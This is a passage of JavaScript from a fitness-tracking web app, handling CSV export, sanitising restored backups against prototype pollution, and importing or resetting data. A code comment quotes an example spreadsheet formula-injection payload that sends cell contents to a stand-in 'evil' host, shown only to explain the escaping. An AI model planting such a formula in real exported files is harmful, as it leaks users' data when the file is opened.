        if (d) rows.push([localDay(e.date), d.name, e.value, d.unit]);
      });
      return rows;
    },
    activity: () => {
      const rows = [['Date','Type','Duration(min)','Intensity','Calories','Distance','HR','Notes']];
      state.activityLog.forEach(e => {
        rows.push([e.date, e.type, e.durationMin, e.intensity, e.calories, e.distance ? `${e.distance} mi` : '', e.hr || '', e.notes || '']);
      });
      return rows;
    },
  };
  const rows = exporters[type]?.();
  if (!rows || rows.length <= 1) { toast('No data to export yet', { type: 'danger' }); return; }
  // Quoting is not enough on its own: Excel and Sheets still evaluate a cell
  // whose text begins with =, +, - or @, so an exported note of
  // `=HYPERLINK("http://evil/?"&A1)` runs when the file is opened. Prefixing a
  // single quote makes the spreadsheet treat it as text. Notes are the user's
  // own, but they can also arrive from an imported backup or a third-party CSV.
  const csvCell = (c) => {
    const v = String(c ?? '');
    const safe = /^[=+\-@\t\r]/.test(v) ? `'${v}` : v;
    return `"${safe.replace(/"/g, '""')}"`;
  };
  const csv  = rows.map(r => r.map(csvCell).join(',')).join('\n');
  const blob = new Blob([csv], { type: 'text/csv' });
  deliver(blob, `fitness-forge-${type}-${localDateStr()}.csv`);
};

// Reduce a restored backup to the shape this app writes. Unknown top-level
// keys are dropped rather than carried along: `__proto__`, `constructor` and
// `prototype` among them, so nothing in a backup can reach Object.prototype
// even if a future loader stops using spread.
const BACKUP_KEYS = [
  'onboarded', 'profile', 'program', 'currentPhase', 'currentWeek',
  'workoutLog', 'sessions', 'cardioLog', 'nutritionLog', 'bodyLog', 'sleepLog',
  'activityLog', 'achievements', 'prs', 'customExercises', 'streak', 'settings',
  'gymProfiles', 'activeGymId', 'goalProgram', 'challenge', 'bodyMapTray',
  'bodyMapSel', 'metricDefs', 'metricLog', 'gamify', 'p500',
  // These four were missing — the list said 'fasting', a key the app never
  // writes — so restoring a backup silently dropped the whole fasting history,
  // any fast in progress, HIIT progress and the Overload rotation.
  'fastingLog', 'activeFast', 'hiitState', 'overloadState',
  'exPrefs', 'exNotes', 'exRest', 'savedWorkouts', 'recoveryAdj', 'eased', 'myPlans', 'easyWeek', 'gear', 'coach',
];
function sanitizeBackup(parsed) {
  const out = {};
  for (const k of BACKUP_KEYS) {
    if (!Object.prototype.hasOwnProperty.call(parsed, k)) continue;
    out[k] = parsed[k];
  }
  out.prs = pruneIdMap(out.prs);
  out.customExercises = pruneIdMap(out.customExercises);
  for (const [id, ex] of Object.entries(out.customExercises)) {
    const clean = cleanCustomExercise(ex);
    if (clean) out.customExercises[id] = clean; else delete out.customExercises[id];
  }
  out.metricDefs = cleanMetricDefs(out.metricDefs);
  out.metricLog = cleanMetricLog(out.metricLog, out.metricDefs);
  return out;
}

// What is here now is copied first, so a wrong file is not the end of it.
window.restoreText = async (text) => {
  let parsed = null;
  try { parsed = JSON.parse(text); } catch { /* said below */ }
  if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed) || !parsed.onboarded) return toast('That is not a Fitness Forge backup.', { type: 'danger' });
  // A backup is an UNTRUSTED file: it is a thing a user can be sent. Reducing
  // it here means a hostile one is defused before it is stored; the boot scrub
  // in store.js then catches anything an older build left in storage.
  const safe = JSON.stringify(sanitizeBackup(parsed));
  await keepCopy('restore');
  const routes = (Array.isArray(parsed.routes) ? parsed.routes : []).slice(0, 3000).map((x) => ({ id: Number(x?.id), date: String(x?.date || '').slice(0, 40), route: cleanRoute(x?.route) })).filter((x) => Number.isFinite(x.id) && x.route);
  try { localStorage.setItem('fitness_forge_v1', safe); } catch { return toast('There is not enough room to restore that.', { type: 'danger' }); }
  await putRoutes(routes);
  window.location.reload();
};
window.importData = (evt) => {
  const file = evt.target.files?.[0];
  // Clear the picker, or choosing the same file again fires no change event.
  evt.target.value = '';
  if (!file) return;
  const reader = new FileReader();
  reader.onload = (e) => {
    let n = -1;
    try { const p = JSON.parse(e.target.result); if (p?.onboarded) n = Array.isArray(p.workoutLog) ? p.workoutLog.length : 0; } catch { /* not ours */ }
    if (n < 0) return toast('That is not a Fitness Forge backup.', { type: 'danger' });
    _restoring = e.target.result;
    sheet({ id: 'restore-ask', title: 'Restore this backup?', body: `<p>It has ${n} workout${n === 1 ? '' : 's'}; the app has ${(state.workoutLog || []).length} now. It replaces everything here. What you have now is kept as a copy on this device, so you can go back.</p>`, foot: '<button class="btn btn-fire btn-lg w100" onclick="restoreGo()">Restore</button>', onClose: () => { _restoring = null; } });
  };
  reader.readAsText(file);
};
let _restoring = null;
window.restoreGo = () => { if (_restoring) window.restoreText(_restoring); };

window.resetAsk = () => sheet({ id: 'reset-ask', title: 'Delete everything?', body: '<p>Every workout, measurement, note and photo on this device goes, with the copies kept of them. A backup file you saved somewhere else is not touched.</p>', foot: '<button class="btn btn-danger btn-lg w100" onclick="closeSheet(\'reset-ask\');resetProgram()">Delete everything</button>' });
